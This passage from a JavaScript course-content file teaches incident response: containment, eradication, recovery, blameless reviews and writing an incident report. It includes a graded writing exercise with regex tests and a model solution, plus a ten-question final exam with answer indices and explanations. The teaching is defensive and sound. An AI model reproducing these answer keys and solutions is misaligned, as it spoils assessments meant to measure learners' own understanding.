              do: 'Pull the cable and watch the lights',
              see: 'The link light goes dark and the traffic to 198.51.100.7 stops. The two other machines on the list show no new connections. You write the time in your log.',
            },
            {
              do: 'Check the other two machines',
              ask: 'Both machines had talked to the server. What do you do?',
              replies: ['Assume they are fine', 'Examine them for the same signs, and isolate them if they show any', 'Reboot them'],
              right: 1,
              why: 'Anything the infected host reached may be infected too. Check each for the same indicators before you call the incident contained.',
            },
          ],
          record: 'In your own words: why is keeping the machine powered on part of good containment?',
          after: 'Contained does not mean over. It means the harm stopped growing.',
        },
      },
      {
        say: 'Eradication removes the attacker’s way in: malware, back doors, rogue accounts, and the hole they came through. Miss one and they walk back in.',
        board: {
          title: 'Eradicate, then recover',
          lines: [
            'Eradicate: remove malware, extra accounts, back doors',
            'Fix the hole: patch, close the port, add MFA',
            'Recover: rebuild or restore from a known-good backup',
            'Reset passwords after you know the full scope',
            'Return in stages, and watch closely',
          ],
        },
      },
      { say: 'For a badly compromised machine, the safe answer is to rebuild it from a clean image, not to clean it. You cannot be sure you found everything.' },
      {
        check: {
          ask: 'A ransomware attack hit a server. Backups from two days ago exist and test clean. What is the safest recovery step?',
          replies: ['Pay the attacker and use their decryption tool', 'Rebuild the server and restore from the clean backup, after closing the hole', 'Restore from backup straight away onto the same infected machine', 'Delete the backups to be safe'],
          right: 1,
          why: 'Restore onto a clean rebuilt machine, and close how they got in, or it happens again. Payment is no guarantee of data back, so it is a business and legal decision, not step one.',
        },
      },
      { say: 'Tell people what you know, plainly, and what you do not know yet. Update them on a schedule. Silence breeds rumor.' },
      { say: 'After recovery, keep watching closely for a few weeks. Attackers often come back through a door you missed.' },
      { say: 'In the U.S., tell your lawyer early and ask about reporting to law enforcement. The FBI’s IC3 takes cybercrime reports.' },
      {
        say: 'Last, the report. An executive wants impact and cost. An engineer wants the timeline and the root cause. Write for both.',
        board: {
          title: 'An incident report',
          lines: [
            'Summary: what happened, in plain words',
            'Timeline: key events, in UTC',
            'Impact: systems, data, people, cost',
            'Root cause: how they got in; why we missed it',
            'Actions taken, and what we will change',
          ],
        },
      },
      {
        check: {
          ask: 'Which sentence belongs in an executive summary?',
          replies: ['The attacker used a Bash reverse shell with a two-stage payload', 'An attacker guessed one password and reached one server. No data was taken; it is fixed', 'Dave should have used a better password'],
          right: 1,
          why: 'A manager needs what happened, the impact and the state now, in plain words. Technical detail belongs in a later section, and blame has no place.',
        },
      },
      { say: 'Hold a lessons-learned meeting within a couple of weeks, while memories are fresh. Keep it blameless: ask what let it happen, not who failed.' },
      {
        code: {
          title: 'Write the executive summary',
          kind: 'write',
          prompt: 'Using the facts below, write a short incident summary for the company’s manager, in plain words. Facts: On March 14 at 02:44 UTC an attacker logged in to the file server by guessing the admin password after 15 failed tries. They created an account named support2 and downloaded one script. The logs show no data taken. At 03:05 the server was disconnected from the network. The password was changed, the account removed, and two-factor sign-in was turned on.',
          starter: 'Some guy hacked us because Dave was careless with the password. It was a bad night. We fixed it.',
          tests: [
            { name: 'Between 45 and 110 words', words: [45, 110] },
            { name: 'Says when it happened (March 14 or 02:44)', uses: 'march 14|02:44', flags: 'i' },
            { name: 'Names the account support2', uses: 'support2' },
            { name: 'Says the server was disconnected, isolated or contained', uses: 'disconnect|isolat|contain|unplug|offline|cut off', flags: 'i' },
            { name: 'Says what was changed (password or two-factor)', uses: 'password|two-factor|2fa|mfa', flags: 'i' },
            { name: 'No blame words', lacks: '\\b(careless|lazy|stupid|negligent|fault)\\b', flags: 'i' },
          ],
          hints: [
            'Open with what happened and when: the date, the time, and the server.',
            'Then say how they got in, what they did, what the logs show was taken, how you stopped it, and what you changed.',
          ],
          solution: 'On March 14 at 02:44 UTC an attacker logged in to the file server after guessing the admin password in 15 tries. They created an account named support2 and downloaded one script. The logs show no data was taken. At 03:05 we disconnected the server from the network. We changed the password, removed the account and turned on two-factor sign-in.',
          review: 'Plain words, what and when first, the facts only, what was stopped and what changed, and no blame on any person.',
          after: 'Short, factual and blameless. A manager can act on that.',
        },
      },
      { note: { prompt: 'Write one thing you would change in your own life or workplace after this class.', example: 'Turn on two-factor sign-in for my email today.' } },
      { pause: PAUSE },
    ],
    recap: [
      'Containment stops the spread without destroying evidence: block, disable, isolate or unplug, and keep the machine on.',
      'Eradication removes the attacker’s access and fixes the hole; recovery rebuilds or restores from a clean backup, in stages.',
      'A report has a summary, a UTC timeline, the impact, the root cause and what changes.',
      'A lessons-learned review is blameless: what let it happen, not who failed.',
    ],
    words: [
      { term: 'containment', means: 'actions that stop an incident from spreading or doing more harm' },
      { term: 'eradication', means: 'removing the attacker’s malware, accounts and ways back in' },
      { term: 'recovery', means: 'returning systems to normal service from a clean state' },
      { term: 'root cause', means: 'the underlying reason the incident was possible' },
      { term: 'lessons learned', means: 'the review after an incident that finds what to change' },
      { term: 'blameless review', means: 'a review that asks what failed in the process, not who to punish' },
    ],
    homework: {
      deed: 'Write a one-page incident report on a real breach in the news',
      how: 'Pick a publicly reported breach. In a document, write the five report parts: a plain summary, a short timeline, the impact, the likely root cause, and three changes that would have helped. Use only what the public reports say, and mark anything you are guessing.',
    },
  },
];

export const EXAM = [
  {
    ask: "Your monitoring shows a service account logging in at 3 a.m. from an overseas address, then copying a database. What is this?",
    replies: ["An incident", "An ordinary event", "A false alarm, because it was only a service account", "A routine backup"],
    right: 0,
    why: "Unexpected access followed by data movement threatens confidentiality. That is an incident, and the response plan starts.",
  },
  {
    ask: "Which phase of incident response is done before any incident, and decides how well the rest goes?",
    replies: ["Containment", "Lessons learned", "Preparation", "Eradication"],
    right: 2,
    why: "Preparation, such as the plan, contacts, tools and logging, is built in advance. You cannot write it in the middle of the incident.",
  },
  {
    ask: "Which is the best first step with a running machine that is infected and talking to an attacker?",
    replies: ["Power it off", "Wipe the drive", "Install antivirus on it", "Disconnect the network and keep it powered on"],
    right: 3,
    why: "Disconnecting stops further harm. Staying powered on keeps memory, the most volatile evidence. The other choices destroy or change it.",
  },
  {
    ask: "Which item is the most volatile, and so collected first?",
    replies: ["A backup tape", "The contents of RAM", "A file on the hard drive", "A log kept on a remote server"],
    right: 1,
    why: "Memory vanishes at power-off. Disk and remote logs last longer, and archives longest. Collect the most fleeting first.",
  },
  {
    ask: "Why does an investigator image a drive through a write blocker and then work from a copy?",
    replies: ["Looking at the original would change it", "It is faster", "Write blockers fix malware", "It frees up disk space"],
    right: 0,
    why: "Even opening files can change access times, and booting rewrites data. The original is kept sealed so its state can be proved.",
  },
  {
    ask: "The hash of an original drive is A. The hash of the image is B, and B differs from A in one character. What now?",
    replies: ["Accept it as close enough", "Change the hash to A in your notes", "Treat the image as not exact and make a new one", "Delete the original"],
    right: 2,
    why: "Any difference in a hash means the data differs. A forensic copy must match exactly, so image again and record why.",
  },
  {
    ask: "A court asks how you know nobody tampered with a seized laptop. Which record answers that?",
    replies: ["The IR plan", "The firewall log", "The lessons-learned report", "The chain of custody"],
    right: 3,
    why: "The chain of custody lists every holder, time and place from seizure to court. A gap invites doubt that the evidence is unchanged.",
  },
  {
    ask: "A Windows server in U.S. Eastern Standard Time (UTC−5) logged an event at 20:30. What is that in UTC?",
    replies: ["15:30 the same day", "01:30 the next day", "20:30 the same day", "01:30 the same day"],
    right: 1,
    why: "UTC is five hours ahead, so add five: 25:30, which is 01:30 on the next calendar day.",
  },
  {
    ask: "The logs show many failed logins from one address, then a success for the same account, then a new user account. What is the likely story?",
    replies: ["A user forgot a password and then got a new job", "A system update", "A guessed login followed by a back-door account", "A printer fault"],
    right: 2,
    why: "Repeated failures then a success suggests guessing. A new account soon after is a common way to keep access after the first password is changed.",
  },
  {
    ask: "After a breach, what is the point of a blameless lessons-learned review?",
    replies: ["To find which process or control failed so it can be fixed", "To decide whom to fire", "To avoid writing a report", "To change the logs"],
    right: 0,
    why: "People hide mistakes when blamed. Asking what let it happen finds the weaknesses in processes and controls, which are what you can fix.",
  },
];
